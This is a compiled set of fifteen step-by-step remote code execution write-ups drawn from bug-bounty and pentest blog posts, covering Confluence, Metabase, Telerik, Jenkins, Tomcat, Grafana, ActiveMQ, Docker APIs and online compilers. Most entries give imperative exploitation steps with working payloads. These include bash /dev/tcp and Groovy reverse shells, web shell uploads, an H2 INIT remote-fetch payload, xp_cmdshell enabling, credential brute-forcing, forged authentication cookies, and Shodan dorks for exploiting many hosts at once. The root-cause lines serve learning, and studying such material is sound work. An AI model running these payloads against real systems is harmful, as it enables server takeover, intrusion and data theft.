# Remote Code Execution — Techniques

15 step-by-step write-ups.

## HTTP PUT Method Enabled for Arbitrary File Write Leads to RCE

**Target:** NotYourAverageBoards (file-upload surface)

1. Discover that the web server accepts the `PUT` method (OPTIONS/`curl -X OPTIONS` shows it allowed).
2. `curl -X PUT https://target/shell.txt --data 'test'` — the file is written to the webroot.
3. Escalate the content to a web shell: `curl -X PUT https://target/shell.jsp --data '<% ... %>'` (or `.php`/`.aspx` matching the stack).
4. Request `https://target/shell.jsp?cmd=id` — the server executes it.
5. Report the misconfigured PUT method with the upload and execution proof.
Root cause: The web server exposed the HTTP PUT method on a writable webroot without authentication, so an attacker could upload a script and execute arbitrary commands.

> Source: https://medium.com/@pawarpushpak36/bug-bounty-chronicles-exploiting-the-put-method-for-remote-code-execution-rce-c2782bea61da

---

## Five Routes to RCE in Real Engagements (SQLi, Command Injection, Traversal, LFI, Upload)

**Target:** multiple pentest engagements

1. SQLi to RCE: use the DB engine's file/command primitives — MySQL `INTO OUTFILE` into the webroot or `LOAD_FILE`, PostgreSQL `COPY ... FROM PROGRAM`, MSSQL `xp_cmdshell`.
2. Command injection: find features that shell out (ping, DNS lookup, PDF/format converters) and break out of the argument with `;`/`|`/`$()`.
3. Path traversal: hit download/export handlers with `../../../../etc/passwd` and look for file-write variants.
4. LFI: include logs, sessions or uploaded files (`/proc/self/environ`, PHP session files) to execute code.
5. File upload: bypass extension/MIME filters (double extension, `.phtml`, content-type spoof, magic bytes) and reach the upload directory.
Root cause: Each RCE stemmed from unsanitised input reaching a dangerous sink — database file/command primitives, OS command construction, unvalidated file paths and upload extension checks.

> Source: https://medium.com/@red.whisperer/5-ways-i-got-rces-99a78901ba33

---

## Finding 150+ Confluence instances vulnerable to CVE-2022-26134 with Shodan automation

**Target:** Atlassian Confluence (many organisations)

**Severity/Bounty:** Not stated (zero-day, CVE assigned)

1. Build Shodan dorks for Confluence: `http.component:"atlassian confluence"`, `http.favicon.hash:-305179312`, `http.title:"Log In - Confluence" 200`.
2. Script the Shodan API to collect matching IPs and confirm `/login.action`.
3. Send the CVE-2022-26134 OGNL injection in the URI path to each instance.
4. 150+ hosts were vulnerable to unauthenticated OGNL RCE.
Root cause: Confluence's URI handling passes attacker-controlled OGNL into the expression evaluator before authentication, so a crafted path executes server-side code.

> Source: https://abhishekmorla.medium.com/how-i-was-able-to-find-150-vulnerable-applications-to-cve-2022-26134-a-zero-day-rce-e2b40cf766cf

---

## Exposed Docker API to host RCE, repeated across 10+ companies

**Target:** Orange (telecom) and other organisations

**Severity/Bounty:** Not stated

1. Nmap the organisation's external ranges and look for Docker API ports (2375/2376).
2. Connect with `docker -H tcp://host:2375 ps`; an unauthenticated API answers.
3. Create a container mounting the host filesystem (`-v /:/host`) and chroot into it.
4. Read/write host files and execute commands - host-level RCE. The same technique worked on 10+ companies.
Root cause: The Docker daemon API is exposed to the internet without TLS/client authentication, and any container created through it can mount the host filesystem.

> Source: https://omar0x01.medium.com/orange-arbitrary-command-execution-75ba7f283d53

---

## Telerik UI CVE-2017-9248: dp_crypto recovered the DialogHandler key and uploaded an ASPX shell

**Target:** Bug bounty target running Telerik UI for ASP.NET AJAX (<= 2017.1.118)

**Severity/Bounty:** Not stated

1. Fingerprint: `Telerik.Web.UI.WebResource.axd?type=rau` or `Telerik.Web.UI.DialogHandler.aspx` in the app's responses/JS - Telerik UI for ASP.NET AJAX.
2. Confirm the vulnerable version (works up to and including 2017.1.118) - the dialog handler uses a weak machineKey-based encryption ("encryption oracle").
3. Recover the key: `python3 dp_crypto.py k -u https://target/Telerik.Web.UI.DialogHandler.aspx` (the dp_crypto tool by Bishop Fox / bao7uo class of exploit).
4. The tool prints the recovered key and a crafted dialog-handler URL that opens the file manager.
5. Browse to that URL - the file manager is exposed without authentication.
6. Upload an ASPX web shell through the file manager (if remote file permissions allow). Use a minimal cmd shell, e.g. fuzzdb `cmd.aspx`.
7. Request the uploaded shell to confirm command execution, then report CVE-2017-9248 with the version and the upload path.
Root cause: The Telerik dialog handler encrypts its parameters with a weak, recoverable key, so an unauthenticated attacker can forge a valid file-manager session and upload a web shell.

> Source: https://p4n7h3rx.medium.com/how-i-got-bounty-within-5-mins-f1448f6db9b5

---

## Shodan found SAP Commerce /hac with admin:nimda, and the Groovy console gave RCE

**Target:** SAP Commerce (Hybris) administrative console (bounty program, redacted)

**Severity/Bounty:** Critical RCE (bounty not stated)

1. Shodan `ssl:target.com` returned a host serving SAP Commerce; `dirsearch` found `/hac/login/` - the Hybris Administrative Console.
2. Try the documented factory credentials on `/hac/login/`: `admin` / `nimda` (also `admin`/`admin`, and the customer-specific values from Cloudnir's Hybris console list).
3. As admin, open the Consoles tab: `/hac/console/scripting/` executes Groovy/BeanShell against the running JVM.
4. For a non-destructive proof run `"id".execute().text` (or `println "id".execute().text`) and read the output in the console response. For the full PoC use the standard Groovy socket-pump: `String host="..."; int port=...; String cmd="/bin/bash"; Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start(); Socket s=new Socket(host,port); InputStream pi=p.getInputStream(),pe=p.getErrorStream(),si=s.getInputStream(); OutputStream po=p.getOutputStream(),so=s.getOutputStream(); while(!s.isClosed()){...}`.
5. Search Shodan again for the same `hac` signature to find sibling instances, and report the default-credential + scripting-console chain.
Root cause: The SAP Commerce administrative console was exposed with its factory credentials unchanged and shipped a Groovy scripting console that executes arbitrary code in the application JVM.

> Source: https://0xbartita.medium.com/how-i-got-two-rce-at-bbp-program-0xbartita-232727c5b3f0

---

## Metabase CVE-2023-38646: an unauthenticated setup-token plus an H2 JDBC INIT clause runs commands

**Target:** Metabase < 0.46.6.1 and 1.46.6.1 (Enterprise)

**Severity/Bounty:** Critical pre-auth RCE

1. `GET /api/session/properties` unauthenticated: the response includes `setup-token`, still present on instances that were never fully onboarded.
2. `POST /api/setup/validate` with the token and an H2 connection that runs SQL on connect: `{"token":"<setup-token>","details":{"is_on_demand":false,"engine":"h2","details":{"db":"mem:test","connection-uri":"jdbc:h2:mem:test;INIT=RUNSCRIPT FROM 'http://<collab>/poc.sql'"}}}`.
3. `poc.sql` contains `CREATE ALIAS EXEC AS 'String shellexec(String cmd) throws java.io.IOException { Runtime.getRuntime().exec(cmd); }'; CALL EXEC('curl http://<collab>/rce')`.
4. Watch the Collaborator for the callback: the JDBC driver loads the remote SQL and executes it server-side.
5. Fingerprint the version from `/api/session/properties` or the static bundle; 0.46.6.1 / 1.46.6.1 and above are fixed.
6. Report the setup-token exposure plus the H2 `INIT` RCE, and recommend blocking `/api/setup/*` if an upgrade cannot be immediate.
Root cause: The setup validation endpoint accepted an unauthenticated setup token and let the client choose the JDBC URL, so an H2 `INIT` clause executed attacker SQL and Java during connection.

> Source: https://infosecwriteups.com/cve-2023-38646-metabase-pre-auth-rce-866220684396

---

## Regular users could upload 'extensions' to the tracking panel's admin area, and the extension JavaScript ran on the server

**Target:** Student tracking application (bounty program, redacted)

**Severity/Bounty:** Critical RCE

1. Create a normal (non-admin) account and open the admin panel's "add extension" feature - the page loads for any authenticated user, there is no authorization check.
2. Build the extension the admin UI expects: a ZIP containing a JavaScript file with the extension code plus a JSON file with name/version/description.
3. Put a reverse-shell payload in the JS file, e.g. `require('child_process').exec('bash -c "bash -i >& /dev/tcp/192.168.0.143/9999 0>&1"')`.
4. Upload the ZIP - the extension is accepted and installed without complaint.
5. The extension code is executed server-side by Node, so the shell connects to your listener; when the rules require a minimal proof, run `id`/`whoami` first instead of opening an interactive shell.
6. Report the missing role check on the admin upload plus the fact that extension code runs with the application's privileges.
7. Side note: the same missing check usually repeats on sibling features (avatar/photo upload, data export) - test each of them from a normal account.
Root cause: The admin-only extension upload endpoint performed no role check, and the uploaded extension JavaScript was executed by the backend with the application's privileges.

> Source: https://medium.com/@nithissh/rce-on-applications-tracking-admin-panel-fdc7e8320366

---

## Shodan's org filter found the asset, an odd port exposed the Tomcat manager, and the default credentials gave RCE

**Target:** Bugcrowd public programme (company Inc.)

**Severity/Bounty:** Critical (remote code execution)

1. Pick the asset from the certificate data rather than from the web: a Shodan query on the organisation (`org: Company, Inc.`) returned a host with unusual ports open and Tomcat 8.5.32 in the banner.
2. Follow the non-standard ports: `naabu`/`nmap` on the host plus `httpx -sc -td -server` showed an HTTP service on port 8333 running another Tomcat.
3. Search for the product's known issues (`searchsploit "tomcat 7"`) - the classic CVEs did not apply here, so keep going with the service itself.
4. Directory fuzzing on `http://ip:8333` found `/manager` and `/host-manager` answering 401 - the manager is deployed but protected.
5. Try the factory credentials with Hydra against `/manager/html`: `hydra -L tomcat-usernames -P tomcat-passwords ip -s 8333 http-get /manager/html` - the default pair works.
6. With the manager logged in, upload a WAR (or use the JSP shell upload in the manager) and browse to it: code execution on the server.
7. Report the chain - exposed manager on a non-standard port, default credentials, unrestricted deployment - and note that the port should not be reachable from the internet at all.
Root cause: A Tomcat manager on a non-standard port was protected only by the default credentials, which gave full deployment rights and therefore remote code execution.

> Source: https://medium.com/@yousefmoh15/how-i-got-rce-in-one-of-bugcrowds-public-programs-5725c8dc46ce

---

## Grafana with the default admin password, then SQL Server over Windows authentication, then xp_cmdshell

**Target:** Internal pentest, Grafana 10 on Windows (the pattern applies to bug bounty too)

**Severity/Bounty:** Critical (remote code execution)

1. Log in with the factory credentials `admin:admin` on the Grafana instance.
2. Look around before you stop: an nmap of the host showed Prometheus on 9090 and, more usefully, Microsoft SQL Server on 1433 - the database the Grafana instance is already talking to.
3. Grafana lets you add data sources, and SQL Server is one of them. Add it with the local host, the database name, and - the key - the authentication type set to Windows Authentication: with single sign-on enabled for SQL Server, Grafana authenticates with the system session and no database credentials are needed.
4. The connection succeeds, and from there the data source is a query console against the production database.
5. Enable command execution: `EXEC sp_configure 'show advanced options', 1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE` and then call `xp_cmdshell` for the command output.
6. Report the chain in full: default Grafana credentials, an authenticated data source that does not require credentials of its own, and a database engine that can run operating-system commands.
7. Takeaway: default credentials are the entry, not the finding - the interesting part is what the admin can reach from there, so keep going in a pentest and report the chain.
Root cause: Grafana was left with its default admin password, and its SQL Server data source authenticated with the host's Windows session, which gave a query console on the production database and, via xp_cmdshell, command execution on the server.

> Source: https://medium.com/@konqi/exploiting-grafana-to-achieve-remote-command-execution-5eb0f99cb107

---

## Jenkins RCE chain - unauthenticated /asynchPeople/ leaks users, password reuse grants login, /script Groovy console executes

**Target:** jenkins.nc.opensource.REDACTED.COM

**Severity/Bounty:** duplicate

1. During recon, spot a domain containing 'jenkins' (jenkins.nc.opensource.REDACTED.COM).
2. Enumerate known Jenkins endpoints: /asynchPeople/, /script, /credentials/, /configure/, /configureSecurity/.
3. /asynchPeople/ is accessible WITHOUT authentication (misconfiguration) - it leaks existing usernames and email addresses.
4. Try the leaked usernames against the login with common/reused passwords - find one valid credential and reach the dashboard.
5. The user has access to /script (the Groovy script console): execute "whoami".execute().text and cat /etc/passwd via println "cat /etc/passwd".execute().text - remote code execution proof.
6. (Report ended as duplicate.)

Root cause: Jenkins /asynchPeople/ requires no authentication and leaks account names; weak/reused credentials then allow login, and the Groovy script console provides unrestricted code execution.

> Source: https://medium.com/@imusabkhan/struggling-rce-on-jenkins-instance-8851af98b7e6

---

## Sitecore chain - Device Simulator config read leaks Telerik keys, enabling CVE-2019-18935 deserialization RCE

**Target:** Sitecore (Telerik UI components)

**Severity/Bounty:** -> (PoC: server shutdown DLL)

1. Chain prerequisite: the Sitecore Device Simulator vulnerability allows reading arbitrary configuration/license files from the Webroot (covered in the earlier parts of the series).
2. Use the file read to retrieve web.config and extract the Telerik encryption keys (Telerik.Web.UI.DialogParametersEncryptionKey / similar).
3. Compile a PoC DLL (DllMain with ExitWindowsEx(EWX_SHUTDOWN|EWX_FORCE, 0) on DLL_PROCESS_ATTACH) to demonstrate impact.
4. Clone https://github.com/noperator/CVE-2019-18935 and update /RAU_crypto/RAU_crypto.py with the keys from web.config.
5. Fire the deserialization: python3 CVE-2019-18935.py -u 'https://<host>/Telerik.Web.UI.WebResource.axd?type=rau' -v '2018.3.910.45' -n '4.8.4494.0' -t -p <DLL> - the DLL lands in the website root and executes (RCE).
6. Affected Telerik versions: 2011.1.315 to 2019.3.1023; mitigations per Sitecore hotfix and Telerik controls security article.

Root cause: A file-disclosure flaw exposes the Telerik UI encryption keys from web.config, after which the Telerik.Web.UI.WebResource.axd RAU deserialization (CVE-2019-18935) permits arbitrary DLL upload and execution.

> Source: https://medium.com/@nilayp799/reverse-engineering-sitecore-vulnerabilities-3-ba8a99563ca4

---

## Odd single port to RCE - ActiveMQ on 54663 fingerprinted and hit with CVE-2023-46604

**Target:** bamboo.target.com (undisclosed program)

**Severity/Bounty:** -> (first RCE, bounty + bonus)

1. Maintain a weekly subdomain refresh: subfinder -dL domains (then subdomains of subdomains: -dL subdomains.txt) plus amass enum -passive -norecursive -noalts, merged and deduplicated into targets.txt.
2. Port-scan in the background: dnsx to filter resolving hosts, split into groups of 15, then nohup naabu -list <file> per group; merge results into ports.out.
3. Triage heuristic: manually review hosts with only 3-10 OPEN PORTS - a lone strange high port is usually a forgotten or internal service; hosts with thousands of open ports are often honeypots.
4. bamboo.target.com shows a single odd port 54663; nmap -sSCV identifies Apache ActiveMQ.
5. Match the version against known CVEs - vulnerable to CVE-2023-46604 (OpenWire deserialization of ExceptionResponse class).
6. Run the public exploit - immediate RCE; file a detailed report (full reproduction detail earns triager goodwill and often a bonus).
7. Technique: periodic re-scans catch newly deployed services, and the few-open-ports heuristic surfaces forgotten middleware (message brokers, schedulers, admin panels) that carries unpatched CVEs.

Root cause: An Apache ActiveMQ instance exposed on an unconventional port is running a version vulnerable to CVE-2023-46604, allowing unauthenticated remote code execution via the OpenWire protocol.

> Source: https://mchklt.medium.com/how-i-found-my-first-rce-f80073626fff

---

## .NET report-template RCE to machineKey theft to forged ASPXAUTH master cookies

**Target:** private pentest, .NET application (multi-client)

**Severity/Bounty:** -> (support-user RCE -> master privesc -> all clients compromised)

1. Start as a low-privilege 'support' user that can access report views/creators.
2. Examine the application's source/bundled code to identify the third-party REPORT GENERATOR and its version - find a known CVE indicating the report template executes code.
3. Download an actual report template - it is an XML file containing C# code that the server executes at preview time.
4. Modify the embedded C# to copy web.config to a web-accessible location: System.IO - string srcfile = @"D:/inetpub/wwwroot/Web.config"; string destfile = @"D:/inetpub/wwwroot/<random>.txt"; File.WriteAllText(destfile, File.ReadAllText(srcfile));
5. Locate the web root by trial (C:\, D:\, E:\ drives; Full Path Disclosures help) - preview the report: the code executes and writes the file.
6. Fetch <random>.txt unauthenticated - it contains the web.config including the machineKey (validationKey/decryptionKey).
7. Decrypt the ASPXAUTH authentication cookie with AspDotNetWrapper using the stolen keys - plaintext looks like [20,1,"COMPANYNAME",null,039400].
8. Discover the ID semantics: the first number is the user ID and ID 1 is the MASTER ID - change the ID, re-encrypt with the machineKey, replay the cookie: you are the master user.
9. Cross-client escalation: all clients of the system share the same machineKeys - cookies forged for one application are accepted by every other client's instance, compromising the whole customer base.
10. Technique: (1) report/template generators that accept user XML with embedded code are RCE surfaces even for low-privilege roles; (2) machineKey theft via web.config read (File.ReadAllText -> web-readable drop) unlocks ASPXAUTH/ViewState forgery; (3) decrypt a legit cookie FIRST to learn the claim layout, then forge - the leading integer is commonly the user/tenant ID with 1 = master; (4) shared machineKeys across client instances turn one compromise into full multi-tenant takeover.

Root cause: The report generator executes C# embedded in user-supplied templates without sandboxing, and the shared machineKey in web.config allows forging ASPXAUTH authentication cookies with an arbitrary master user ID across every client instance.

> Source: https://medium.com/@ph4nt0mbyt3/rce-exploitation-via-report-upload-leveraging-machinekeys-to-forge-aspxauth-cookies-to-privesc-50d38991da2e

---

## Online compilers with live fs/os modules - file read to reverse shell

**Target:** online JS and Python compilers (11 tested, 9 vulnerable)

**Severity/Bounty:** reverse shells obtained on 9/11 compilers (first report duplicate)

1. Test online JavaScript compilers for an unsandboxed 'fs' module: run a script that calls fs.readFile('/etc/passwd', 'utf8', ...) and logs the data - many accept the module and return the file.
2. For impact escalation, switch to online PYTHON compilers and test the 'os' module: import os; print(os.popen('cat /etc/passwd').read())
3. Sweep the class: collect online compilers via quick Google searches; 9 of 11 tested Python compilers allowed arbitrary command execution.
4. Demonstrate full control with a reverse shell from the compiler runtime.
5. Caveat for reporting: many vendors argue the VM is ephemeral ('runs in virtual environments') - scope the report to what the runtime can REACH (host files, internal network, metadata) rather than the VM itself; expect duplicates - this surface is widely reported.
6. Technique: (1) online compilers are a class-sweep target: one module-import test covers the whole category; (2) the fs->file-read / os->command ladder is the impact ladder; (3) ephemeral-VM defenses are countered by proving access to persistent or shared resources from the runtime.

Root cause: The online compiler runtimes executed user code with unrestricted filesystem (fs) and operating-system (os) module access, allowing arbitrary file reads and command execution including reverse shells.

> Source: https://medium.com/@amal_n47h/path-traversal-and-rce-in-online-compilers-454a446effca
